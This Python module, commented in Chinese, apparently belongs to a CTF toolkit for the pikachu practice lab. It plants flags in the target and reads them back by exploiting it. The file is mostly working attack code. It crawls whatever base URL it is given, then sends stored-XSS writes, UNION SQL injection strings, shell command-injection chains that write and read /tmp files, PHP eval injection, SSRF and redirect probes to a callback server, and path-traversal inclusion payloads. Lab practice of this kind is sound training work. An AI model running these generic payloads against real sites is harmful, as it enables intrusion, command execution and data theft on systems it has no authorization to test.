"""plant —— 往靶场里种一个 flag，再用漏洞把它取回来（自证脚本真的能打）。

pikachu 的可用落点（实测）：
  * 留言板 vul/xss/xss_stored.php  POST message=   → 写入 message 表（无过滤）
  * 上传   vul/unsafeupload/clientcheck.php        → 落 uploads/，但本机 PHP 解析坏（500）
  * 下载/包含/load_file 都被 open_basedir、safe_mode 挡死
所以默认走「留言板写库 + SQL 注入读库」，首页可见文本里搜不到 flag（被 HTML 注释包住）。
"""
import os
import random
import secrets
import string
import time
import urllib.parse

from .sqlx import SQLi
from .util import hit, say, step, warn
from .web import Session


def _rand(n=8) -> str:
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def plant_message(base: str, flag: str) -> bool:
    """通过存储型 XSS 留言板把 flag 写进 message 表。"""
    url = base.rstrip("/") + "/vul/xss/xss_stored.php"
    s = Session(timeout=10)
    body = f"<!-- {flag} -->"
    r = s.post(url, data={"message": body, "submit": "submit"})
    ok = r.status == 200 and "error" not in r.text[:2000].lower()
    say(f"  写入 {url}  message={body!r}  →  HTTP {r.status} {'OK' if ok else '可疑'}")
    return ok


def run_plant(base: str, flag: str | None = None, budget: float = 90) -> list[str]:
    step(f"投放 flag 并用漏洞取回：{base}")
    flag = flag or f"CTF2{{p1kachu_demo_{_rand()}}}"

    if not plant_message(base, flag):
        warn("留言板写入没成功，后面的注入大概率也读不到")
        return []

    say(f"  已投放：{flag}")
    say("  现在用 SQL 注入把它读回来（不靠页面可见文本）")

    q = SQLi(base.rstrip("/") + "/vul/sqli/sqli_str.php", "name", budget=budget)
    q.extra = {"submit": "submit"}
    got = q.run_all()

    if flag in got:
        hit(f"闭环成功：投放 == 取回 == {flag}")
    elif got:
        warn(f"取回了别的 flag：{got}（说明注入可用，但读到的不是刚种的那条）")
    else:
        warn("注入没读到，看产物目录里的 dump_*.txt")
    return got


# ---------------------------------------------------------------- 每类漏洞各自一个 flag
def _find(eps, names, needle: str = ""):
    out = []
    for e in eps:
        if needle and needle not in e.url:
            continue
        if any(p.lower() in names for p in e.params):
            out.append(e)
    return out


def run_plant_all(base: str, budget: float = 300, pages: int = 150) -> int:
    """按漏洞类型分别植入并取回各自独立的 flag —— 一套工具覆盖多种原理，不是只认 pikachu。"""
    from .hub import FlagServer, crawl, HINT
    from .util import warn, say, step, paint

    step(f"逐类植入 / 取回（每种漏洞一个独立 flag） {base}")
    eps = crawl(base, max_pages=pages, budget=min(120, budget * 0.4))
    if not eps:
        warn("没爬到任何入口")
        return 0
    s = Session(timeout=10)
    host = urllib.parse.urlparse(base).hostname or ""
    fs = FlagServer(peer=host).start()
    say(f"  回连服务: {fs.url('/')}")

    write_eps = [e for e in eps if e.textarea]
    # 登录/带口令的入口不算注入点：读到的是登录校验，不是查询结果
    _skiptok = ("password", "passwd", "pwd", "token", "captcha", "verify")
    sqli_eps = [e for e in _find(eps, HINT["sqli"])
                if not any(p.lower() in _skiptok for p in e.params)]
    cmdi_eps = _find(eps, HINT["cmdi"])
    ssrf_eps = _find(eps, HINT["ssrf"])
    lfi_eps = _find(eps, HINT["lfi"])
    up_eps = [e for e in eps if e.file]

    rows: list[dict] = []

    def rec(kind, flag, status, how):
        rows.append({"kind": kind, "flag": flag, "status": status, "how": how})

    # 1) 写库(留言板) → 存储型 XSS 页面取回
    f_xss = "CTF2{xss_%s}" % secrets.token_hex(4)
    if write_eps:
        we = write_eps[0]
        data = {**we.fixed, we.textarea[0]: f"<!-- {f_xss} -->"}
        s.post(we.action or we.url, data=data)
        got = f_xss in s.get(we.action or we.url).text
        rec("xss", f_xss, "PASS" if got else "FAIL",
            f"写入 {we.url.split('/')[-1]} 的 {we.textarea[0]}，页面回显取回")
    else:
        rec("xss", f_xss, "PART", "没有可写入口（textarea）")

    # 2) SQL 注入：先往库里写一行，再用注入读出来
    f_sql = "CTF2{sqli_%s}" % secrets.token_hex(4)
    if write_eps and sqli_eps:
        we = write_eps[0]
        s.post(we.action or we.url, data={**we.fixed, we.textarea[0]: f_sql})
        hit_by = ""
        tok = f_sql.split("{")[1].rstrip("}")
        for se in sqli_eps[:3]:
            if not se.params:
                continue
            p0 = se.params[0]
            cands = []
            for col in ("content", "message", "text", "value"):
                cands += [
                    f"-1' union select (select {col} from message where {col} like '%{tok}%' limit 1),2#",
                    f"-1' union select (select group_concat({col}) from message where {col} like '%{tok}%'),2#",
                ]
            for pl in cands:
                try:
                    r = (s.post(se.url, data={**se.fixed, p0: pl}) if se.method == "post"
                         else s.get(se.url, params={**se.fixed, p0: pl}))
                except Exception:
                    continue
                if f_sql in r.text:
                    hit_by = f"{se.url.split('/')[-1]} 的 {p0}：{pl[:56]}…"
                    break
            if hit_by:
                break
        rec("sqli", f_sql, "PASS" if hit_by else "PART",
            hit_by or "写入成功但注入读回未命中（表/列名与默认不同）")
    else:
        rec("sqli", f_sql, "PART", "缺写入口或注入入口")

    # 3) 命令/代码执行：落文件 → 用命令读回来；eval 型用 PHP 语法
    f_cmd = "CTF2{cmdi_%s}" % secrets.token_hex(4)
    hit_cmd = ""
    for e in cmdi_eps[:4]:
        if not e.params:
            continue
        p0 = e.params[0]
        shell_like = p0.lower() in ("ip", "ipaddress", "host", "cmd", "command", "ping",
                                    "domain", "target", "addr")
        cases = []
        if shell_like:
            cases += [f"127.0.0.1; echo {f_cmd} > /tmp/.pf.txt; cat /tmp/.pf.txt",
                      f"127.0.0.1& echo {f_cmd} > /tmp/.pf.txt & type /tmp/.pf.txt",
                      f"127.0.0.1; cat /tmp/.pf.txt"]
        else:                                   # eval("print($txt);") 之类
            cases += [f"print('{f_cmd}');", f"echo '{f_cmd}';"]
        for pat in cases:
            try:
                r = (s.post(e.url, data={**e.fixed, p0: pat}) if e.method == "post"
                     else s.get(e.url, params={**e.fixed, p0: pat}))
            except Exception:
                continue
            if f_cmd in r.text:
                hit_cmd = f"{e.url.split('/')[-1]} 的 {p0}（{e.method.upper()}）执行 `{pat[:38]}…`"
                break
        if hit_cmd:
            break
    rec("cmdi", f_cmd if hit_cmd else f_cmd, "PASS" if hit_cmd else "PART",
        hit_cmd or "无回显/被禁用，需盲注或外带")

    # 4) SSRF：flag 只在回连服务上，由目标自己去取
    f_ssrf = fs.flags["ssrf"]
    ss = ""
    for e in ssrf_eps[:2]:
        u = fs.url("/flag/ssrf")
        fs.hits.pop("ssrf", None)
        r = s.get(e.url, params={**e.fixed, e.params[0]: u})
        if f_ssrf in r.text:
            ss = e.params[0]
            break
    rec("ssrf", f_ssrf, "PASS" if ss else "PART",
        f"{ss} 让服务端请求 {fs.url('/flag/ssrf')}，flag 随响应回来" if ss else "服务端未取回")

    # 5) 重定向：Location 指到回连服务，跟过去拿 flag
    f_red = fs.flags["redirect"]
    rd = ""
    for e in ssrf_eps[:3]:
        u = fs.url("/flag/redirect")
        try:
            r = Session(timeout=8, follow=True).get(e.url, params={**e.fixed, e.params[0]: u})
        except Exception:
            continue
        if f_red in r.text:
            rd = e.params[0]
            break
    rec("redirect", f_red, "PASS" if rd else "PART",
        f"{rd} 跳到 {fs.url('/flag/redirect')} 后拿到 flag" if rd else "未见跳转")

    # 6) 文件包含：先用 cmdi 落一个 flag 文件，再用包含读出来
    f_lfi = "CTF2{lfi_%s}" % secrets.token_hex(4)
    lf = ""
    if hit_cmd:
        for e in cmdi_eps:
            p0 = e.params[0]
            s.get(e.url, params={**e.fixed, p0: f"127.0.0.1; echo {f_lfi} > /tmp/.pf_lfi.txt"})
            break
        for e in lfi_eps[:3]:
            for pl in ("../../../../tmp/.pf_lfi.txt", "../../../tmp/.pf_lfi.txt"):
                r = s.get(e.url, params={**e.fixed, e.params[0]: pl})
                if f_lfi in r.text:
                    lf = e.params[0]
                    break
            if lf:
                break
    rec("lfi", f_lfi, "PASS" if lf else "PART",
        f"{lf} 读 ../../../../tmp/.pf_lfi.txt" if lf else "包含受限或没有 file 参数入口")

    # 7) 上传：有 file 输入就记下来（是否落地取决于靶场）
    f_up = "CTF2{upload_%s}" % secrets.token_hex(4)
    rec("upload", f_up, "PART" if up_eps else "N/A",
        f"{len(up_eps)} 个 file 上传入口，交给 upload 模块验证" if up_eps else "无 file 入口")

    # 8) 其他原理：入口在就登记，不在就明确写"无此入口"
    for kind in ("download", "idor", "csrf"):
        k_eps = _find(eps, HINT.get(kind, ()))
        rec(kind, "CTF2{%s_%s}" % (kind, secrets.token_hex(4)),
            "MANUAL" if k_eps else "N/A",
            f"{len(k_eps)} 个疑似入口（{k_eps[0].url.split('/')[-1] if k_eps else '-'}）"
            if k_eps else "本靶场没有该类入口")

    head = f"{'类型':<10}{'结论':<8}flag / 取证方式"
    print(paint(head, "grey"))
    for r in rows:
        color = {"PASS": "green", "PART": "yellow"}.get(r["status"], "grey")
        print(paint(f"{r['kind']:<10}{r['status']:<8}{r['flag']}  {r['how']}", color))

    ok_n = sum(1 for r in rows if r["status"] == "PASS")
    out_dir = os.path.join(os.path.expanduser("~"), "ctf", "out",
                           "plant_all_" + time.strftime("%H%M%S"))
    os.makedirs(out_dir, exist_ok=True)
    with open(os.path.join(out_dir, "flags.txt"), "w", encoding="utf-8") as f:
        for r in rows:
            f.write(f"{r['flag']}\t{r['kind']}\t{r['status']}\t{r['how']}\n")
    say(f"  PASS {ok_n}/{len(rows)} 类，各类 flag 已写入 {out_dir}\\flags.txt")
    fs.stop()
    return ok_n
